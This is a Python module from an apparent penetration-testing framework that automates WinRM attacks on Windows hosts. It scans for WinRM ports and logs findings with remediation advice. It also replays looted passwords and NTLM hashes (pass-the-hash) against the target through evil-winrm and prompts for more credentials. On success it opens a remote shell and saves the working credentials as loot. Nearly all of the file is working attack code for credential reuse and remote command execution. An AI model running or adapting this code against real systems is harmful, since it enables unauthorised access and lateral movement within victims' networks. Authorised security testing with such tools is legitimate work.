import getpass, os, re, subprocess, time
from core import cleanup as Cleanup
from core.colors import Colors
from modules import winrm_scan

_NTLM = re.compile(r"^[0-9a-fA-F]{32}$")

def _resolve(engine):
    return engine.cfg.resolve_tool("evilwinrm") or os.path.exists("/usr/bin/evil-winrm") and "/usr/bin/evil-winrm" or None

def _try(engine, evil, target, user, pwd, ntlm, ports):
    for p in sorted(ports, key=lambda x: x["port"]):
        cmd = [evil, "-i", target, "-u", user]
        cmd += ["-H", ntlm] if ntlm else ["-p", pwd]
        if p["port"] not in (5985, 5986): cmd += ["-P", str(p["port"])]
        if p.get("tls") or p["port"] == 5986: cmd.append("-S")
        try:
            proc = subprocess.Popen(cmd)
            Cleanup.register(proc)
            try:
                rc = proc.wait(timeout=8)
                if rc == 0: return p
            except subprocess.TimeoutExpired:
                proc.wait()
                return p
        except Exception: pass
    return None

def run(engine, target):
    evil = _resolve(engine)
    if not evil:
        Colors.warn("evil-winrm not found — install: gem install evil-winrm"); return
    res = winrm_scan.scan(engine, target)
    ports = res.get("ports") or []
    if not ports:
        Colors.err(f"no WinRM port reachable on {target}"); return
    for p in ports:
        engine.find(title=f"WinRM exposed: {p['port']}/tcp", severity="medium", module="evilwinrm", target=target, description=f"WinRM on {p['port']} ({'HTTPS' if p.get('tls') else 'HTTP'})", remediation="Restrict WinRM to management VLANs; disable HTTP listener.")
    hit = None
    if engine.loot:
        for c in engine.loot.get_creds():
            if c.get("target") != target: continue
            sec = c.get("secret", "")
            nt = sec if _NTLM.match(sec) else None
            engine.log(f"trying {c.get('user')}")
            hit = _try(engine, evil, target, c.get("user",""), None if nt else sec, nt, ports)
            if hit:
                engine.find(title=f"RCE via WinRM: {target}\\{c.get('user')}", severity="critical", module="evilwinrm", target=target, description=f"WinRM auth as {c.get('user')} port {hit['port']}", evidence=f"user={c.get('user')}", remediation="Restrict WinRM; enforce MFA.")
                engine.extra_blocks["winrm"] = {"target": target, "port": hit["port"], "user": c.get("user")}
                return
    try:
        user = input(Colors.prompt("username> ")).strip()
        pwd = getpass.getpass(Colors.prompt("password (or NTLM hash)> "))
    except (KeyboardInterrupt, EOFError): return
    if user and pwd:
        nt = pwd if _NTLM.match(pwd) else None
        hit = _try(engine, evil, target, user, None if nt else pwd, nt, ports)
        if hit:
            if engine.loot: engine.loot.add_cred({"user": user, "secret": pwd, "kind": "ntlm" if nt else "password", "source": "evilwinrm", "service": "winrm", "port": hit["port"], "target": target})
            engine.find(title=f"RCE via WinRM: {target}\\{user}", severity="critical", module="evilwinrm", target=target, description=f"WinRM auth as {user}", evidence=f"user={user}", remediation="Restrict WinRM; enforce MFA.")
            engine.extra_blocks["winrm"] = {"target": target, "port": hit["port"], "user": user}
        else:
            Colors.err("WinRM auth failed on all ports")
